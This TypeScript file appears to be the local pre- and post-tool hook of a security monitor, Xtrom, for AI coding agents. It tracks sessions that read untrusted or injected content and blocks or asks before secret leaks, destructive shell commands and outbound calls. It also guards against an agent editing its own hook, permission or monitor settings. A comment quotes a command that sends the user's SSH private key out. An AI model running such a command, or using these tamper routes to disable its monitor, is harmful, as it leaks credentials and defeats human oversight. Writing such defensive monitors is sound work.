  if (op.typed.some((t) => typedSecret(t, op.kind === "exec"))) {
    const tainted = origins.length > 0;
    return localDecision(tainted ? "BLOCK" : "STEP_UP", "browser_secret_entry", "local:browser",
      "This puts what looks like a secret into a web page"
      + (tainted ? " after the session read untrusted content." : ". Confirm it's something you asked for."),
      "local.browser_secret_entry", origins);
  }
  return null;
}

export function decide(payload: Json, state: State, stateOk: boolean, client = "claude-code"): Decision {
  const toolName = String(payload.tool_name ?? "");
  const input = inputOf(payload);
  let [action, isSink] = classifyTool(toolName, input);
  if (state.origins.length && (toolName === "Bash" || toolName === "PowerShell") && action === "local_shell"
      && !(toolName === "Bash" && judgeCommand(String(input.command ?? "")))) {
    action = "shell_unrecognized";
  }
  const secretGuarded = secretGuard(toolName, input, action, [...state.origins]);
  if (secretGuarded) return secretGuarded;
  const bop = classifyBrowser(toolName, input);
  if (bop) {
    const guarded = browserGuard(bop, [...state.origins]);
    if (guarded) return guarded;
    // A click after data entry may be the one that sends it, whatever the button is called.
    if (action === "browser_interact" && state[BROWSER_PENDING]) { action = "browser_submit"; isSink = true; }
  }
  const policy = localPolicy();
  const text = toolText(input);
  // Labeled directly when not a hint: trusted() would re-run the entropy backstop over URLs.
  const val = (name: string, data: unknown, hint: boolean): Value =>
    hint ? secret(data, `secret_hint:${name}`) : { data, label: { trust: "TRUSTED", isSecret: false, origin: `agent:${name}` } };
  const args: Record<string, Value> = { input: val("input", text, secretHint(text, toolName === "Bash" || toolName === "PowerShell" || bop?.kind === "exec")) };
  if (action === "http_post" || action === "http_fetch") {
    const cmd = String(input.command || input.url || text);
    const m = /https?:\/\/[^\s'")]+/.exec(cmd);
    if (m) args.url = val("url", m[0], false);
  }
  if (!stateOk && isSink) throw new Error("session taint state unreadable");
  // A search goes to the search provider, not to an address the agent chose; a secret in one is still refused.
  const tainted = state.origins.length > 0 && !LOCAL_ONLY.has(action) && toolName !== "WebSearch";
  return engineDecide(action, args, policy, 0, { identity: `${client}-local`, contextTainted: tainted });
}

function auditLine(payload: Json, d: LocalDecision, origins: string[], p: LocalPaths, mode: string, client: string) {
  ensurePrivateDirs(p);
  const line = {
    ts: new Date().toISOString().replace(/\.\d{3}Z$/, "Z"),
    session_id: String(payload.session_id ?? ""),
    tool_name: String(payload.tool_name ?? ""),
    hook_event_name: String(payload.hook_event_name ?? ""),
    verdict: d.verdict,
    reason_code: d.reasonCode,
    taint_origins: origins.slice(0, 16),
    mode,
    ...(d.rule ? { rule: d.rule } : {}),
    ...localAttribution(client),
  };
  appendFileSync(p.audit, sortedJson(line) + "\n", { mode: 0o600 });
  chmodQuiet(p.audit, 0o600);
}

export function readConfig(p: LocalPaths): Json {
  try {
    const c = JSON.parse(readFileSync(p.config, "utf8"));
    return c && typeof c === "object" && !Array.isArray(c) ? c : {};
  } catch { return {}; }
}

/** The session's untrusted origins as coarse telemetry tags ('web:evil.example' → 'web', 'mcp:jira' →
 *  'mcp:jira'). Never a host, path or content — the raw origins stay in the local audit. */
function originTags(origins: string[], limit = 8): string[] {
  const tags: string[] = [];
  for (const o of origins) {
    const t = originTag(o);
    if (!tags.includes(t)) tags.push(t);
    if (tags.length >= limit) break;
  }
  return tags;
}

function report(payload: Json, d: Decision, mode: string, p: LocalPaths, client: string,
  contextFlags: string[] = [], origins: string[] = [], taintSource = false): void {
  // Prefer the 0600 config written by `install --token` (the tamper guard keeps the agent out of
  // ~/.xtrom); env vars are the fallback, but the agent's own shell can read those.
  const cfg = readConfig(p);
  const url = process.env.XTROM_CONTROL_PLANE_URL || (cfg.control_plane_url as string | undefined);
  const token = process.env.XTROM_TOKEN || (cfg.token as string | undefined);
  if (!url || !token) return;
  try {
    const event = decisionEvent(`${client}-local`, d, {
      sessionId: String(payload.session_id ?? ""), mode, contextFlags, taintSource, ...localAttribution(client),
    });
    // The engine only knows proven per-arg taint (none here: the hook can't trace data across tool
    // calls), so name the session's origins as coarse tags on a context-tainted decision.
    const sources = event.taint_sources as unknown[] | undefined;
    if (event.context_tainted && !(sources && sources.length) && origins.length) event.taint_sources = originTags(origins);
    Object.assign(event, signalDetail(String(payload.tool_name ?? ""), inputOf(payload)));
    if (event.secret_in_args) {
      const kinds = secretKinds(toolText(inputOf(payload)), ["Bash", "PowerShell"].includes(String(payload.tool_name ?? "")));
      if (kinds.length) {
        event.secret_types = kinds;
        // present vs LEAVING: a secret in a local edit is not the same event as one in a push/upload
        event.secret_at_egress = event.sink_class === "egress";
      }
    }
    // Decouple delivery from this short-lived hook process: a cold HTTPS round-trip outlives the hook,
    // so spool the event locally (fast, durable) and ensure a detached shipper delivers it. Non-blocking.
    if (spoolEvent(p, event)) ensureShipper(p);
  } catch { /* never affects the developer's tool call */ }
}

/** `rule`: which rule of a check matched, for the local audit log. */
type LocalDecision = Decision & { rule?: string };

/** A hook-level verdict that never reached the engine (tamper guard, fail-safe). */
function localDecision(verdict: Verdict, action: string, layer: string, reason: string, reasonCode: string, origins: string[]): Decision {
  return {
    verdict, action, layer, identity: "", reason, reasonCode, policyVersion: "", sinkClass: "",
    // No proven per-arg taint at hook level; the session's taint is CONTEXT taint, as coarse tags.
    tainted: false, taintSources: originTags(origins), secretInArgs: false,
    contextTainted: origins.length > 0, latencyUs: 0,
  };
}

/** Shell commands that are hard to undo, and wrong far more often than right when an agent runs them (destructive.ts).
 *  Asked for even in a clean session. Where the agent can only block, deletes to private addresses go through. */
export function catastrophicCheck(toolName: string, input: Json, origins: string[], canAsk = true): LocalDecision | null {
  if (toolName !== "Bash" && toolName !== "PowerShell") return null;
  const hit = findDestructive(String(input.command || ""), toolName === "PowerShell", !canAsk);
  if (!hit) return null;
  return { ...localDecision("STEP_UP", "shell_catastrophic", "local:destructive", `This can delete or overwrite a lot at `
    + `once (${hit[1]}) and is hard to undo. Confirm it's something you asked for.`, "local.catastrophic", origins), rule: hit[0] };
}

function failSafe(action: string, toolName: string, origins: string[]): Decision {
  return localDecision("STEP_UP", action, "local:fail-safe",
    `Xtrom local state unavailable; ask before running ${toolName || "tool"}`, "local.fail_safe_state", origins);
}

export function tamperCheck(toolName: string, input: Json, origins: string[]): Decision | null {
  const text = toolText(input);
  if (XTROM_HOME_RE.test(text)) {
    return localDecision("BLOCK", "xtrom_tamper", "local:tamper", "Xtrom's own state, config and runtime "
      + "(~/.xtrom) are off-limits to the agent. Change them yourself in a terminal.", "local.tamper_protected", origins);
  }
  const shell = toolName === "Bash" || toolName === "PowerShell";
  const writes = ["Write", "Edit", "MultiEdit", "NotebookEdit"].includes(toolName);
  if ((shell || writes) && XTROM_ENV_RE.test(text)) {
    return localDecision("STEP_UP", "xtrom_env", "local:tamper", "This sets an Xtrom environment override, "
      + "which can relocate or loosen protection. Confirm it's something you asked for.", "local.env_override", origins);
  }
  const target = shell ? text : String(input.file_path ?? input.notebook_path ?? "");
  if ((shell || writes) && SHELL_STARTUP_RE.test(target)) {
    return localDecision("STEP_UP", "shell_startup", "local:tamper", "This changes a shell startup file or "
      + "persistent environment, which every later agent session inherits. Confirm it's something you asked for.",
      "local.shell_startup", origins);
  }
  if (shell && SELF_MANAGE_RE.test(text)) {
    return localDecision("STEP_UP", "xtrom_self_manage", "local:tamper", "This reinstalls, removes or reconnects "
      + "Xtrom, which can switch protection or reporting off. Confirm it's something you asked for.", "local.self_manage", origins);
  }
  if (AGENT_SETTINGS_RE.test(text) || (shell && SHELL_AGENT_DIR_RE.test(text) && SHELL_AGENT_FILE_RE.test(text))) {
    return localDecision("STEP_UP", "agent_settings", "local:tamper", "This touches a coding agent's hook or "
      + "permission settings, which control whether Xtrom runs. Confirm it's something you asked for.",
      "local.settings_change", origins);
  }
  return null;
}

const decisionWord = (v: Verdict): "deny" | "ask" | null => (v === "BLOCK" ? "deny" : v === "STEP_UP" ? "ask" : null);

/** Canonical payload in, [deny|ask|null, reason] out. Records taint on PostToolUse. */
/** Arguments some agents' shell tools take for the folder a command runs in (Gemini `directory`, Codex `workdir`,
 *  Windsurf `cwd`; the gateway's list too). Parity: hook.SHELL_DIR_ARGS. */
export const SHELL_DIR_ARGS = new Set(
  "cwd workdir working_dir working_directory workingdirectory directory dir path folder chdir".split(" "));

/** A shell call as the line a shell would run: `cd '<dir>' && <command>` for each folder it names (matched without
 *  regard to case). The command is judged where it runs: `echo x > pre-commit` in `.git/hooks` writes a git hook. */
export function withShellDir(toolName: string, input: Json): Json {
  const prefix = shellPrefix(toolName, input);
  return prefix ? { ...input, command: prefix + String(input.command ?? "") } : input;
}

export function shellPrefix(toolName: string, input: Json): string {
  if (toolName !== "Bash") return "";
  const folders = [...new Set(Object.entries(input).filter(([k]) => SHELL_DIR_ARGS.has(k.toLowerCase())).map(([, v]) => v)
    .filter((v): v is string => typeof v === "string" && v.trim() !== ""))].sort();
  return folders.map((f) => `cd '${f.replaceAll("'", "'\\''")}' && `).join("");
}

export async function evaluate(payload: Json, p: LocalPaths = paths(), client = "claude-code",
  canAsk = true): Promise<["deny" | "ask" | null, string]> {
  const raw = payload.tool_input;
  let prefix = raw && typeof raw === "object" && !Array.isArray(raw) ? shellPrefix(String(payload.tool_name ?? ""), raw as Json) : "";
  const cwd = typeof payload.cwd === "string" ? payload.cwd : "";
  const root = projectRoot(payload, cwd, p);
  if (cwd.trim() && cwd !== root) prefix = `cd '${cwd.replaceAll("'", "'\\''")}' && ` + prefix;
  return SHELL_PLACE.run([prefix, root], () => evaluateHere(payload, p, client, canAsk));
}

/** The project's folder: the agent's (`CLAUDE_PROJECT_DIR`), else the first folder the session's shell was seen in,
 *  kept with the session. A shell that keeps its folder between calls would otherwise take the project with it: a
 *  bare `cd ~/other` writes nothing, and the next call's writes there would be inside. */
function projectRoot(payload: Json, cwd: string, p: LocalPaths): string {
  const env = process.env.CLAUDE_PROJECT_DIR ?? "";
  if (env.startsWith("/")) return env;
  try { // its own file, claimed once: writing it into the session's state could undo another call's update
    return claimRoot(String(payload.session_id || "unknown"), cwd, p);
  } catch { return cwd; } // the folder is still judged, as the project
}

/** The session's project folder: the first `folder` any of its calls claims (a call that names none claims nothing,
 *  and gets `folder` back if none is claimed yet). Linking a finished file into place either makes it the session's or
 *  fails because another call's is there, so concurrent calls agree on one. */
export function claimRoot(sessionId: string, folder: string, p: LocalPaths): string {
  ensurePrivateDirs(p);
  const file = join(p.sessions, sessionKey(sessionId).replace(".json", ".root.json"));
  if (!folder.trim()) {
    if (!existsSync(file)) return folder;
  } else {
    const tmp = `${file}.${process.pid}.${process.hrtime.bigint()}.new`;
    try {
      writeFileSync(tmp, JSON.stringify({ root: folder }), { mode: 0o600 });
      linkSync(tmp, file);
    } catch (e) {
      if ((e as NodeJS.ErrnoException).code !== "EEXIST") throw e;
    } finally {
      try { unlinkSync(tmp); } catch { /* not made */ }
    }
  }
  const root = JSON.parse(readFileSync(file, "utf8")).root;
  const now = new Date();
  utimesSync(file, now, now); // kept as long as the session is: cleanupStale goes by when a file was last used
  if (typeof root !== "string" || !root) throw new Error("no project folder");
  return root;
}

async function evaluateHere(payload: Json, p: LocalPaths, client: string,
  canAsk: boolean): Promise<["deny" | "ask" | null, string]> {
  const sessionId = String(payload.session_id || "unknown");
  const [state, stateOk] = loadState(sessionId, p);
  const origins = [...state.origins];
  const mode = configMode(p);
  const event = String(payload.hook_event_name ?? "");
  const toolName = String(payload.tool_name ?? "");
  if (event === POST) {
    // What the tool RETURNED, reduced to flags. They ride on later decisions as `context_flags`; content
    // that tries to steer the model (injected instructions, hidden Unicode) also taints, even from a local read.
    const flags = "tool_response" in payload
      ? inspectResult(payload.tool_response).flags.filter((f) => f !== "truncated") : [];
    const untrusted = isUntrustedSource(toolName, inputOf(payload)) || flags.some((f) => STEERING_FLAGS.has(f));
    if (flags.length) {
      const prior = Array.isArray(state.result_flags) ? (state.result_flags as string[]) : [];
      state.result_flags = [...new Set([...prior, ...flags])].sort();
    }
    if (untrusted) {
      const origin = originForEvent(toolName, inputOf(payload));
      if (!origins.includes(origin)) origins.push(origin);
      state.origins = origins.slice(0, MAX_ORIGINS);
      delete state.corrupt;
      const bop = classifyBrowser(toolName, inputOf(payload));
      if (bop?.kind === "input") state[BROWSER_PENDING] = true;
      else if (bop && ["interact", "submit", "navigate"].includes(bop.kind)) delete state[BROWSER_PENDING];
    }
    if (untrusted || flags.length) saveState(sessionId, state, p);
    return [null, ""];
  }
  if (event !== PRE) return [null, ""];
  let d: LocalDecision;
  try {
    const local = stopCheck(toolName, inputOf(payload), origins, p)
      ?? tamperCheck(toolName, inputOf(payload), origins)
      ?? catastrophicCheck(toolName, inputOf(payload), origins, canAsk);
    if (local?.verdict === "BLOCK") d = local;
    else {
      // A local "ask" never softens the engine's refusal: `curl -X DELETE -d @~/.ssh/id_rsa …` is still blocked.
      let judged: Decision | null = null;
      try { judged = decide(payload, state, stateOk, client); } catch (e) { if (!local) throw e; }
      d = judged && (!local || judged.verdict === "BLOCK") ? judged : local!;
    }
  } catch {
    if (!sinkUnjudged(toolName, inputOf(payload))) return [null, ""];
    d = failSafe("tool_call", toolName, origins);
  }
  d = { ...d, identity: `${client}-local` };
  try { auditLine(payload, d, origins, p, mode, client); } catch { /* audit is best-effort; the verdict still applies */ }
  // A web/MCP/shell-fetch call is where untrusted content ENTERS the session: mark it a taint source.
  report(payload, d, mode, p, client, Array.isArray(state.result_flags) ? state.result_flags as string[] : [],
    origins, isUntrustedSource(toolName, inputOf(payload)));
  if (mode === "monitor") return [null, ""];
  return [decisionWord(d.verdict), d.reason || "Xtrom policy decision"];
}

/** Any supported agent's native payload in, that agent's enforcement output out. */
export async function handleAgent(raw: Json, agent: string = DEFAULT_AGENT, eventHint: string | null = null,
  p: LocalPaths = paths()): Promise<HookOutput> {
  const adapter = getAdapter(agent);
  const payload = adapter.normalize(raw, eventHint);
  const [word, reason] = await evaluate(payload, p, adapter.client, adapter.canAsk);
  return adapter.render(String(payload.hook_event_name ?? ""), word, reason);
}

/** Claude Code protocol: stdout JSON or null. */
export async function handle(payload: Json, p: LocalPaths = paths()): Promise<Json | null> {
  return (await handleAgent(payload, "claude", null, p)).stdout;
}

async function readStdin(): Promise<string> {
  const chunks: Buffer[] = [];
  for await (const c of process.stdin) chunks.push(c as Buffer);
  return Buffer.concat(chunks).toString("utf8");
}

export function parseHookArgs(argv: string[]): { agent: string; event: string | null } {
  let agent = DEFAULT_AGENT, event: string | null = null;
  argv.forEach((tok, i) => {
    for (const flag of ["--agent", "--event"]) {
      const val = tok.startsWith(flag + "=") ? tok.slice(flag.length + 1) : tok === flag && i + 1 < argv.length ? argv[i + 1] : null;
      if (val !== null) { if (flag === "--agent") agent = val; else event = val; }
    }
  });
  return { agent, event };
}

function emit(o: HookOutput): number {
  if (o.stdout) process.stdout.write(JSON.stringify(o.stdout) + "\n");
  if (o.stderr) process.stderr.write(o.stderr + "\n");
  return o.exitCode;
}

const STRICT_REASON = "Xtrom couldn't check this tool call, and this machine runs Xtrom in strict mode, so it is blocked";

/** Strict mode (managed fleets): a hook that can't decide blocks the call instead of letting it run. On with
 *  `xtrom install --strict` (config, shared with the Python SDK) or XTROM_HOOK_STRICT=1; the environment can only
 *  turn it on (parity: state.strict). */
export function isStrict(p: LocalPaths = paths()): boolean {
  if (["1", "true", "yes"].includes((process.env.XTROM_HOOK_STRICT ?? "").trim().toLowerCase())) return true;
  try { return readConfig(p).strict === true; } catch { return false; }
}

/** Strict mode's answer when the hook can't decide: deny through the agent's own protocol, else exit 2 (every
 *  supported agent treats exit 2 from a pre-tool hook as a block). After the call there is nothing to block. */
function refuse(agent: string, event: string | null): number {
  if (["post", "posttooluse", "after"].includes((event ?? "").toLowerCase())) return 0;
  try { return emit(getAdapter(agent).verdict("deny", STRICT_REASON)); } catch {
    process.stderr.write(STRICT_REASON + "\n");
    return 2;
  }
}

/** How long the hook may spend deciding (parity: hook._BUDGET_SECONDS). Agents stop waiting for a hook after about 10
 *  seconds and then run the call, so a decision that is still working must not run out the agent's clock. */
export const BUDGET_MS = 6000;
/** Payloads smaller than this are decided in-process: a worker costs ~40 ms a call, and the checks are linear, so a
 *  small payload can't take long (the slowest of the hostile shapes in known-local.test.ts takes under 50 ms, against
 *  a budget of 6000). The Python hook forks for every call (~1 ms). */
const WORKER_FROM_BYTES = 2048;
const TIMEOUT_REASON = "Xtrom couldn't finish checking this call in time; ask before running it";

/** The answer when deciding took too long. Nothing here reads the call's content, which is what was slow: before the
 *  call, ask (deny in strict mode); after it, count the session as having read untrusted content. */
/** After a call whose output wasn't checked (too slow, or the check failed): count it as untrusted content. */
function markUnchecked(canon: Json, origin: string): void {
  try {
    const p = paths(), sessionId = String(canon.session_id ?? "unknown");
    const [state] = loadState(sessionId, p);
    const origins = [...(state.origins ?? [])];
    if (!origins.includes(origin)) origins.push(origin);
    state.origins = origins.slice(0, 64);
    saveState(sessionId, state, p);
  } catch { /* best effort: the call has already run */ }
}

function timedOut(payload: Json, agent: string, event: string | null): HookOutput {
  const adapter = getAdapter(agent);
  const canon = adapter.normalize(payload, event);
  const ev = String(canon.hook_event_name ?? "");
  if (ev === POST) {
    markUnchecked(canon, "unchecked:timeout");
    return adapter.render(ev, null, "");
  }
  return adapter.render(ev, isStrict() ? "deny" : "ask", TIMEOUT_REASON);
}

/** handleAgent, in a worker the hook stops waiting for after `budgetMs` (a busy worker can be terminated; the main
 *  thread can't interrupt itself). */
export async function decideWithinBudget(payload: Json, agent: string, event: string | null,
  budgetMs = BUDGET_MS, workerFrom = WORKER_FROM_BYTES): Promise<HookOutput> {
  if (JSON.stringify(payload).length < workerFrom) return handleAgent(payload, agent, event);
  const worker = new Worker(new URL(import.meta.url), { workerData: { xtromHookDecision: { payload, agent, event } } });
  let timer: ReturnType<typeof setTimeout> | undefined;
  try {
    const answer = await Promise.race([
      new Promise<HookOutput | null>((done) => {
        worker.once("message", (m: HookOutput | null) => done(m));
        worker.once("error", () => done(null));
        worker.once("exit", () => done(null));
      }),
      new Promise<"timeout">((done) => { timer = setTimeout(() => done("timeout"), budgetMs); }),
    ]);
    if (answer === "timeout") return timedOut(payload, agent, event);
    if (!answer) throw new Error("the hook's decision failed"); // main's fail-safe answers
    return answer;
  } finally {
    clearTimeout(timer);
    await worker.terminate();
  }
}

// The worker side of decideWithinBudget: this module is its own worker, so the installed runtime needs no extra file.
if (!isMainThread && (workerData as { xtromHookDecision?: unknown } | null)?.xtromHookDecision) {
  const { payload, agent, event } = (workerData as { xtromHookDecision: { payload: Json; agent: string; event: string | null } })
    .xtromHookDecision;
  handleAgent(payload, agent, event).then((o) => parentPort!.postMessage(o), () => parentPort!.postMessage(null));
}

/** Hook entrypoint. Returns the process exit code (2 = block, for agents that deny by exit status). */
export async function main(argv: string[] = []): Promise<number> {
  const { agent, event } = parseHookArgs(argv);
  let payload: Json = {};
  try {
    const raw = await readStdin();
    if (!raw.trim()) return isStrict() ? refuse(agent, event) : 0; // nothing to decide on
    const parsed = JSON.parse(raw);
    if (!parsed || typeof parsed !== "object" || Array.isArray(parsed)) return isStrict() ? refuse(agent, event) : 0;
    payload = parsed;
    return emit(await decideWithinBudget(payload, agent, event));
  } catch {
    let strict = false;
    try { strict = isStrict(); } catch { strict = false; }
    try {
      const adapter = getAdapter(agent);
      const canon = adapter.normalize(payload, event);
      const isSink = sinkUnjudged(String(canon.tool_name ?? ""), inputOf(canon));
      const ev = String(canon.hook_event_name ?? "");
      if (ev === POST) markUnchecked(canon, "unchecked:error");
      if (strict) return ev ? emit(adapter.render(ev, "deny", STRICT_REASON)) : refuse(agent, event);
      return emit(adapter.render(ev, isSink ? "ask" : null,
        "Xtrom local hook failed safely; ask before running this sink tool"));
    } catch {
      if (strict) return refuse(agent, event);
    }
  }
  return 0;
}
